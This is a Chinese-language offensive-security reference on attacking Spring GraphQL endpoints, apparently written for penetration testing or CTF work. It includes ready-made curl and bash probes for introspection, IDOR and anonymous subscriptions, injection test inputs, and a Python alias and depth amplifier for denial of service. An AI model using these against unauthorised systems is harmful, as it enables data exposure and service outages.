---
title: Spring GraphQL 安全攻击面
categories: ["web"]
topics: ["GraphQL 内省泄露", "字段级鉴权缺失", "别名与深度放大 DoS", "订阅鉴权"]
signals: ["spring-graphql", "graphql.introspection.enabled", "graphiql", "__schema", "subscription"]
load_when: 目标暴露 /graphql 端点、返回 JSON 含 data/errors 结构，需判断内省、字段级授权、查询放大或订阅鉴权问题时载入
---

# Spring GraphQL 安全攻击面

> **适用版本**：Spring Boot 2.7–3.5 的 `spring-boot-starter-graphql`（Spring GraphQL 1.0–1.4、graphql-java 19–22）；端点由 `spring.graphql.*` 配置
> **最后更新**：2026-12-06
> **覆盖**：内省与 GraphiQL 暴露、字段级鉴权（`@PreAuthorize` 只在 controller 不在 resolver）、别名批量与深度嵌套放大、查询串拼接注入、WebSocket 订阅鉴权、与 Actuator 的组合
> **参考**：Spring GraphQL 参考文档、GraphQL 规范（Introspection）、OWASP GraphQL Cheat Sheet、graphql-java instrumentation

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage
第一信号：`POST /graphql` 带 `{"query":"{__typename}"}` 返回 `{"data":{"__typename":"Query"}}` —— 端点存在。若直接返回 `{"errors":[{"message":"..."}]}`，说明解析器在，只是查询写错，仍可继续内省。

第二信号：`/graphiql`（或 `/graphiql/index.html`）能打开交互式 UI，且 `spring.graphql.schema.introspection.enabled` 未关闭 —— 完整的 schema、字段、参数、枚举、mutation 全部可以直接点出来，等于免费源码级文档。

5 分钟 bash 清单（`T` 换目标）：

```bash
# 1. 端点存在性与默认路径
for p in /graphql /graphiql /api/graphql /graphql/schema /playground; do
  printf '%-16s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' "http://T$p")"
done
# 2. 最小查询（区分「端点不存在」与「查询写错」）
curl -s -X POST http://T/graphql -H 'Content-Type: application/json' \
  -d '{"query":"{__typename}"}'; echo
# 3. 内省是否开启
curl -s -X POST http://T/graphql -H 'Content-Type: application/json' \
  -d '{"query":"{__schema{types{name kind}}}"}' | head -c 600; echo
# 4. GET 通道（便于缓存投毒与 CSRF）
curl -s -G http://T/graphql --data-urlencode 'query={__typename}' | head -c 200; echo
# 5. 错误回显里的实现细节
curl -s -X POST http://T/graphql -H 'Content-Type: application/json' \
  -d '{"query":"{noSuchField}"}' | head -c 600; echo
# 6. WebSocket 订阅端口（握手是普通 GET，升级头是关键）
curl -s -o /dev/null -w 'ws=%{http_code}\n' -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' http://T/graphql
```

| 现象 | 推断 |
| --- | --- |
| `{__typename}` 返回 `Query` | 端点存活，可继续内省 |
| `__schema` 返回 `types[]` | 内省开启（默认开启），schema 可完整落地 |
| `errors[].message` 含 Java 类名/堆栈 | 异常未脱敏，可能泄露实体字段与服务结构 |
| `/graphiql` 200 | 交互式 UI 可访问，通常无鉴权 |
| `data` 里出现空数组而非报错 | resolver 静默吞异常，字段级逻辑可能没走到 |
| WS 握手 101 | 订阅通道开放，鉴权需单独验证 |
| 单个请求内多个 alias 都执行 | 存在批量放大面 |

## 核心知识点

### 1. 内省与 GraphiQL 暴露
- 默认路径：`spring.graphql.path`（默认 `/graphql`，Boot 3.4 起有改名讨论，需核实为 `spring.graphql.http.path` 的版本）；`spring.graphql.graphiql.path`（默认 `/graphiql`）；`spring.graphql.websocket.path`（默认 `/graphql`，与 HTTP 同路径，靠 `Upgrade` 分流）。
- 内省开关：`spring.graphql.schema.introspection.enabled=false` 会禁掉 `__schema` 与 `__type`，但 **`__typename` 仍可用**，且错误信息里的「Did you mean ...」字段建议仍会泄露字段名 —— 关闭内省不是关闭 schema 泄露。
- GraphiQL 的默认状态随版本变化（Boot 2.7 有 WebMVC 时倾向开启，3.x 默认关闭，需核实具体小版本）。判据只有实测：直接 GET。
- 内省落地后优先看三样东西：所有 `Mutation` 的入参（写操作面）、所有返回 `ID` 的对象（IDOR 面）、所有 `Subscription`（长连接面）。
- `spring.graphql.schema.printer.enabled=true` 会在启动时把 schema 打到日志/生成 `schema.graphql`；若该文件被打进静态资源目录，可能直接 `GET /schema.graphql` 拿到。

### 2. 字段级鉴权缺失（本类最高频漏洞）
- 典型结构：`@Controller` 上的 `@QueryMapping` 返回聚合对象，实体内部各字段由 `@SchemaMapping` resolver 懒加载。开发者在 controller 方法上写 `@PreAuthorize("hasRole('ADMIN')")`，**只保护了根查询**，嵌套字段的 resolver 完全不经过该注解。
- 更隐蔽的两种：
  - `@BatchMapping`（DataLoader 批处理）无法携带每个父对象的鉴权上下文，常被写成「按 ID 批量取全部字段」，攻击者用别名把 `id` 换成别人的 ID 即越权（IDOR）。
  - `@PreAuthorize` 放在 `@Controller` 类上时，Spring 的代理只拦公共方法入口，`@SchemaMapping` 若在**另一个** bean 里则完全不受该类注解约束。
- 方法级鉴权是否生效还取决于 `@EnableMethodSecurity`/`@EnableReactiveMethodSecurity`（WebFlux 栈要后者）。没有开启时，注解是纯装饰。
- 判定方法：同一查询分别用匿名、普通用户、管理员三种身份执行，逐字段比对 `data` 中每个 key 是否随身份变化。若只有根字段变化、嵌套字段不变，就是字段级缺失。
- 注意 GraphQL 的「部分成功」语义：一个字段抛异常不影响其它字段返回，所以越权数据常常藏在 `data` 里而 `errors` 只有一条无关报错 —— 只看 `errors` 会漏。

### 3. 别名批量与查询放大
- 别名（alias）让一个 HTTP 请求里塞任意多个同名字段：`{a0:user(id:1){email} a1:user(id:2){email} ...}`。HTTP 层限流（按请求数/QPS）完全失效，实际是 N 次 DB 查询。
- 放大倍数取决于：单请求 body 上限（默认约 1MB 级，需实测）、字段数上限（Spring GraphQL 默认无）、resolver 是否走 DataLoader（`@BatchMapping` 会把 N 次合成 1 次，但攻击者用「唯一键」打散批处理即可绕过）。
- 三种配合手法：
  - 别名 + 深层嵌套：一个 alias 里套 20 层关联对象，乘以 100 个 alias。
  - 别名 + Mutation：批量写操作（批量注册、批量下单），业务层去重可能被绕过。
  - 内省 + 别名：先用内省找出「代价最高的字段」（全表扫描类列表字段），再批量打。
- 防护侧一般要自己接 `MaxQueryComplexityInstrumentation` / `MaxQueryDepthInstrumentation`（graphql-java 提供）或 `Instrumentation` 计数别名数；Spring GraphQL/Boot 在 3.x 是否内置 `max-queries` 类属性需核实。**没有内置限制是常态，别假设有。**

### 4. 深度嵌套 DoS
- graphql-java 的 `Parser` 默认不限制嵌套深度，`Document` 会完整解析进内存。自引用类型（`User.friends: [User]`）让攻击者写出几千层嵌套的合法查询，服务端在**校验/执行**阶段才可能因栈深或内存崩掉。
- 崩溃形态有三种：`StackOverflowError`（同步递归解析）、`OutOfMemoryError`（AST 与结果对象放大）、以及 WebFlux 栈下的 event loop 长时间占用（表现为全站 RTT 劣化）。
- 判定要点：用递增深度（100/500/1000/2000）二分找出断裂点，记录响应时间与状态码变化；深度 1 与深度 1000 的响应体大小比可作放大倍数证据。
- 注意 GET 通道：`?query=` 受 URL 长度限制（约 8KB），POST 的 JSON body 限制才是真实上限。

### 5. GraphQL 注入与查询串拼接
- 标准 GraphQL 用变量（`variables`）传参，天然免疫拼接。但代码里常见两种坏味道：
  - 服务端用字符串拼查询：`"{ user(id: \"" + input + "\") { ... } }"` —— input 里带 `") { adminField } #` 之类即可注入额外字段（字段走私），甚至拼出 `mutation`。
  - 客户端把用户输入直接当查询文本转发（代理型 API 网关），等于把整个 schema 暴露给任意查询。
- 另一种是**二次注入**：GraphQL 参数安全地进了 resolver，但 resolver 内部把它拼进 SQL/命令/SpEL。此时 GraphQL 层看不出问题，必须看下游报错（SQL 语法错误、模板异常）。
- SpEL 面：若 `@PreAuthorize` 里出现用户可控值（极少见但存在，例如动态角色名），可触发表达式注入；正常写法不应出现。
- 判定：给每个标量参数喂 `"`、`)`、`#`、`\`、`${7*7}`、`{{7*7}}`，观察 `errors[].message` 是否从「校验失败」变成「解析失败/语法错误」——后者说明输入进入了查询文本层。

### 6. 订阅（Subscription）鉴权
- 订阅走 WebSocket（`spring.graphql.websocket.path`，默认与 HTTP 同 `/graphql`）。握手是一次 HTTP GET，**能**被 `pathMatchers` 覆盖；但握手成功后的每一帧消息不走 HTTP 过滤器链。
- 认证通常靠 `connection_init` 消息里的 payload（token）。服务端若只在握手里读 SecurityContext、却不在每条 `subscribe` 消息上校验，攻击者可以用匿名连接订阅任意 topic。
- Spring 的上下文传播：`SecurityContext` 存在 `ReactorContext` 里，`ReactiveSecurityContextHolder` 取用；在 `WebSocketHandler` 的 `handle` 里没把 context 写回时，resolver 里的 `@PreAuthorize` 看到空上下文 → **静默匿名放行**（需实测，取决于拦截器实现）。
- `spring.graphql.websocket.connection-init-timeout`（默认 60s）决定未 init 的连接存活时间 —— 也是低成本长连接耗资源的入口。
- 判定：用两种身份各建一条 WS，发同样的 `subscribe`，比对首条 `data`。再匿名重复一次；若匿名也拿到数据，即订阅鉴权缺失。

### 7. 与 Actuator / GraphiQL 的组合
- GraphiQL 是静态页面，通常挂在 `/graphiql` 且**不在** `/graphql` 的鉴权规则内 → 内网可达即等于拿到完整 schema。
- Actuator 组合：
  - `/actuator/env`（Boot <3.3 或 `show-values=ALWAYS`）可读 `spring.graphql.*` 配置，确认内省与 GraphiQL 是否开启、端点路径是否被改。
  - `/actuator/mappings`（若暴露）直接列出 `/graphql`、`/graphiql` 的映射与方法，省掉路径枚举。
  - `/actuator/loggers` 可动态把 `org.springframework.graphql` 调到 DEBUG，从日志侧信道观察查询执行。
- 另一类组合是「GraphQL 端点被 WAF 保护而 Actuator 没有」：先打 Actuator 拿配置，再用 GraphQL 的 GET/POST 双通道选可绕过的那个。
- 若 schema 里有 `mutation` 调用了内部服务（发邮件、导出文件），把它和 `/actuator/heapdump` 组合可做「先读内存拿 token，再用 mutation 触发带外动作」。

## 攻击链与解题流程

### Step 1 确认端点与通道
**目的**：确定 GraphQL 端点、可用通道（POST JSON / GET query / WS）与 GraphiQL 暴露面。
**命令**：
```bash
curl -s -X POST http://T/graphql -H 'Content-Type: application/json' -d '{"query":"{__typename}"}'; echo
curl -s -G http://T/graphql --data-urlencode 'query={__typename}' | head -c 200; echo
curl -s -X POST http://T/graphql -H 'Content-Type: application/graphql' -d '{__typename}'; echo
for p in /graphiql /graphiql/ /actuator/mappings; do printf '%-18s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' http://T$p)"; done
```
**前提**：无。
**失败分支**：全 404 → 路径被改，用 `/actuator/mappings` 或常见前缀（`/api/graphql`、`/v1/graphql`）枚举；POST 返回 415 → 只接受 `application/graphql` 或 `application/json` 之一，两种都试。

### Step 2 内省落地 schema
**目的**：拿到全部类型、字段、参数、mutation，作为后续所有测试的地图。
**命令**：
```bash
# 标准内省（部分实现需要完整 query，先用 __schema 探针）
curl -s -X POST http://T/graphql -H 'Content-Type: application/json' \
  -d '{"query":"query{__schema{queryType{name} mutationType{name} subscriptionType{name} types{name kind fields{name args{name type{name kind ofType{name}}}}}}}"}' > schema.json
jq -r '.data.__schema.types[] | select(.kind=="OBJECT") | .name' schema.json | head -40
jq -r '.data.__schema.types[] | .fields[]? | .name' schema.json | sort -u | head -80
```
**前提**：内省未关闭。
**失败分支**：`__schema` 被禁 → 改用字段建议侧信道（喂 `{us}` 看 `Did you mean "user"`），或用 GraphiQL 页面里内联的 schema 缓存；再不行就按常见命名猜（`user/account/order/admin/flag`）。

### Step 3 字段级鉴权探测
**目的**：找出「根字段有保护、嵌套字段无保护」的越权路径。
**命令**：
```bash
# 三种身份各存一份结果再 diff
for who in anon user admin; do
  hdr=(); [ "$who" = "user" ] && hdr=(-H 'Authorization: Bearer USER_TOKEN')
  [ "$who" = "admin" ] && hdr=(-H 'Authorization: Bearer ADMIN_TOKEN')
  curl -s -X POST http://T/graphql -H 'Content-Type: application/json' "${hdr[@]}" \
    -d '{"query":"{me{id email role friends{id email phone}}}"}' > "res_$who.json"
done
diff <(jq -S . res_anon.json) <(jq -S . res_user.json) | head -40
# 直接把 id 换成别人的（IDOR）
curl -s -X POST http://T/graphql -H 'Content-Type: application/json' -H 'Authorization: Bearer USER_TOKEN' \
  -d '{"query":"{user(id:\"2\"){id email phone role}}"}' | jq .
```
**前提**：有至少一个普通用户身份；知道对象 ID 形态（自增 / UUID）。
**失败分支**：全部 401 → 先解决认证；`data` 里字段为 `null` 但 `errors` 为空 → resolver 内部吞了异常，改看服务端日志或换成 `@BatchMapping` 字段试。

### Step 4 放大与深度验证
**目的**：量化单请求能放大多少倍，给出可复现的最小证据。
**命令**：
```bash
# 别名放大：100 个 alias
python3 - <<'PY' > /tmp/alias.json
import json
q = "{" + " ".join(f'a{i}:user(id:"{i}"){{id email}}' for i in range(100)) + "}"
print(json.dumps({"query": q}))
PY
curl -s -o /dev/null -w 'alias100 code=%{http_code} time=%{time_total} size=%{size_download}\n' \
  -X POST http://T/graphql -H 'Content-Type: application/json' --data-binary @/tmp/alias.json
# 深度嵌套：逐级加深
python3 - <<'PY' > /tmp/deep.json
import json
d = 400
q = "{user(id:\"1\"){" + "friends{" * d + "id" + "}" * d + "}}"
print(json.dumps({"query": q}))
PY
curl -s -o /dev/null -w 'deep400 code=%{http_code} time=%{time_total}\n' \
  -X POST http://T/graphql -H 'Content-Type: application/json' --data-binary @/tmp/deep.json
```
**前提**：测试窗口内允许压测；生产环境把别名数降到 20、深度降到 50。
**失败分支**：400 且 message 提到 `complexity`/`depth` → 已装 instrumentation，记录为防护并转 Step 5；连接超时 → 可能是 event loop 被打满，先停手确认服务仍存活。

### Step 5 订阅与组合端点
**目的**：验证 WS 通道能否匿名订阅，以及能否借 Actuator 扩大影响。
**命令**：
```bash
# 用 websocat 做最简订阅（先握手再发 connection_init + subscribe）
websocat -n1 "ws://T/graphql" <<'EOF'
{"type":"connection_init","payload":{}}
{"id":"1","type":"subscribe","payload":{"query":"subscription{orderUpdated{id status amount}}"}}
EOF
# 组合：先看 Actuator 是否泄露 graphql 配置
curl -s http://T/actuator/env | grep -o 'spring.graphql[^"]*' | sort -u | head -20
```
**前提**：有 `websocat`/`wscat`；WS 端点未被网络层拦。
**失败分支**：握手 401 → 说明握手被 Security 覆盖，改试「带合法 token 握手、但匿名 payload 订阅」；`connection_init` 无响应 → 协议实现不同（`graphql-transport-ws` vs 旧 `graphql-ws`），换协议名重试。

## 常见变体与绕过
- **内省降级**：`__schema` 被禁但 `__type(name:"User")` 仍开；字段建议（`Did you mean`）拼出全部字段名；`__typename` 永远可用。
- **GET 通道走私**：`?query=` 配合 CDN 缓存，把带身份的响应缓存给匿名用户（`__typename` 类查询无副作用所以常被错误缓存）。
- **别名批量化**：`a0..a999` 单请求千次查询；配合 `mutation` 做批量撞库/批量领券。
- **片段（fragment）绕过**：把敏感字段塞进 `fragment` 再复用，某些按「查询文本匹配」做审计的工具会漏。
- **指令绕过**：`@include(if:$x)`/`@skip` 让同一段文本在不同变量下取不同字段，静态规则难判。
- **持久化查询绕过**：若服务只允许白名单 query id，则用 `variables` 变化打 IDOR（同一 query 不同变量）。
- **嵌套 + `@BatchMapping` 打散**：给每个父对象唯一键，让 DataLoader 批处理失效，退化成 N 次查询。
- **错误信息注入**：字段名故意写错，靠 `Did you mean "passwordHash"` 反推隐藏字段。
- **订阅 topic 越权**：`subscription{orderUpdated(id:"2")}` 直接订阅他人订单，握手有身份但消息无校验。
- **与 Actuator 组合**：`/actuator/mappings` 找端点、`/actuator/env` 读 `spring.graphql.*`、`/actuator/loggers` 开 DEBUG 观察执行。
- **GraphiQL 直连**：`/graphiql` 不在鉴权规则内时，等于免费 schema 浏览器；有时还能用它发请求（同源，无 CSRF 风险但能读数据）。

## 工具与脚本模板

### 依赖与版本
| 工具 | 版本建议 | 用途 |
| --- | --- | --- |
| curl | ≥7.86 | 基础探测，`-G --data-urlencode` 测 GET 通道 |
| jq | ≥1.6 | schema 与响应结构化，做身份 diff |
| python3 | ≥3.9 | 生成别名/深度 payload |
| websocat / wscat | 最新 | 订阅通道与 `connection_init` 协议测试 |
| graphql-cop / clairvoyance | 最新 | 内省被禁时的 schema 恢复与安全检查 |
| InQL (Burp 插件) | 最新 | 内省落地、批量查询生成 |
| graphql-voyager | 最新 | schema 可视化，快速找高代价字段 |
| hey / k6 | 最新 | 放大倍数与 RTT 量化 |

### 模板 1：身份 × 字段 diff
```bash
#!/usr/bin/env bash
# usage: ./fieldauthz.sh http://T/graphql "USER_TOKEN" "ADMIN_TOKEN"
set -u
ep="$1"; ut="$2"; at="$3"
q='{"query":"{me{id email role friends{id email phone} orders{id amount}}}"}'
for who in anon user admin; do
  case "$who" in
    anon)  curl -s -X POST "$ep" -H 'Content-Type: application/json' -d "$q" > "r_$who.json" ;;
    user)  curl -s -X POST "$ep" -H 'Content-Type: application/json' -H "Authorization: Bearer $ut" -d "$q" > "r_$who.json" ;;
    admin) curl -s -X POST "$ep" -H 'Content-Type: application/json' -H "Authorization: Bearer $at" -d "$q" > "r_$who.json" ;;
  esac
  printf '%-6s keys=%s\n' "$who" "$(jq -r '[paths(scalars)|join(".")]|length' "r_$who.json" 2>/dev/null)"
done
echo '--- anon 与 user 的差异（越小越安全；差异说明鉴权起效，anon 独有字段才是泄露）---'
diff <(jq -S . r_anon.json) <(jq -S . r_user.json) | head -30
```

### 模板 2：别名/深度放大器
```python
#!/usr/bin/env python3
# usage: python3 amp.py http://T/graphql <aliases> <depth>
import json, sys, time, urllib.request
url, n_alias, depth = sys.argv[1], int(sys.argv[2]), int(sys.argv[3])
def post(q):
    req = urllib.request.Request(url, data=json.dumps({"query": q}).encode(),
                                 headers={"Content-Type": "application/json"})
    t = time.time()
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            body = r.read()
            return r.status, len(body), time.time() - t, body[:120]
    except Exception as e:
        return type(e).__name__, 0, time.time() - t, str(e)[:120]
alias_q = "{" + " ".join(f'a{i}:user(id:"{i}"){{id email}}' for i in range(n_alias)) + "}"
print("alias", post(alias_q))
deep_q = "{user(id:\"1\"){" + "friends{" * depth + "id" + "}" * depth + "}}"
print("depth", post(deep_q))
# 基线：单查询，用于算放大倍数
print("base ", post('{user(id:"1"){id email}}'))
```

## 易错点与验证
| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 只看 `errors` 判定权限正常 | `data` 里已返回越权字段，`errors` 只有无关条目 | 分别 jq 出 `data` 与 `errors`，只 diff `data` |
| 认为内省关闭就无泄露 | `__typename` 与字段建议仍可用 | 试 `{__typename}` 与故意写错字段名看建议 |
| 在 controller 注解上找字段级鉴权 | 注解只护根查询 | 逐字段 diff 匿名/普通/管理员三种身份 |
| 用 GET 测放大 | URL 长度限制导致误判「有上限」 | 放大测试一律走 POST JSON |
| 深嵌套导致本地工具超时 | 误判为目标不可用 | 递增深度二分，记录断裂点与耗时曲线 |
| 把 200 当成功 | GraphQL 错误也是 200 | 必须解析 body 的 `data`/`errors` |
| 订阅握手 401 就放弃 | 可能只是握手层被拦，消息层无鉴权 | 带合法 token 握手 + 匿名 payload 订阅 |
| 假设 Boot 内置深度限制 | 多数版本无 `max-queries` 类属性 | 先发深度 1000 查询，看是否 400 且含 `depth` 字样 |
| 用 `application/json` 测所有端点 | 部分实现只收 `application/graphql` | 两种 Content-Type 都试一次 |

## 进阶方向
- 内省被禁时的 schema 恢复：用字段建议（`Did you mean`）配合字典做二分，或借 GraphiQL 前端缓存、`__type` 局部内省、以及错误消息里的类型名逐步还原。
- 复杂度模型：给目标 schema 打一张「字段代价表」（列表字段、外部调用字段、触发写操作的 mutation），把放大攻击从盲打变成按代价选点。
- 订阅协议细节：`graphql-transport-ws` 与旧 `graphql-ws` 的 `connection_init`/`start`/`subscribe` 差异，以及 token 过期后订阅是否被强制断开（不断开即长期越权）。
- 与 DataLoader 对抗：研究让批处理退化的键构造方式（唯一键、高基数键、跨租户键），量化 N+1 放大倍数。
- 持久化查询（APQ）与白名单：验证 `persistedQuery` 扩展是否允许任意 query 回退（`PersistedQueryNotFound` 后的自动注册路径常是后门）。
- 与前端组合：GraphQL 响应常被前端直接渲染，寻找 `__typename` 驱动的组件映射导致的 XSS（字段值进入不转义的富文本组件）。

## 参考来源
1. Spring GraphQL Reference — https://docs.spring.io/spring-graphql/reference/（访问于 2026-12-06）
2. Spring Boot — Application Properties（`spring.graphql.*`） — https://docs.spring.io/spring-boot/appendix/application-properties/index.html（访问于 2026-12-06）
3. GraphQL Specification — Introspection — https://spec.graphql.org/October2021/（访问于 2026-12-06）
4. graphql-java — Instrumentation（深度/复杂度限制） — https://www.graphql-java.com/documentation/instrumentation（访问于 2026-12-06）
5. graphql-java — Security（查询白名单与超时） — https://www.graphql-java.com/documentation/security（访问于 2026-12-06）
6. OWASP GraphQL Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html（访问于 2026-12-06）
7. Spring Security — Method Security — https://docs.spring.io/spring-security/reference/servlet/authorization/method-security.html（访问于 2026-12-06）
8. graphql.org — Security / Authorization 指南 — https://graphql.org/learn/authorization/（访问于 2026-12-06）
9. Spring GraphQL — Subscriptions 与 WebSocket 传输 — https://docs.spring.io/spring-graphql/reference/execution.html（访问于 2026-12-06）
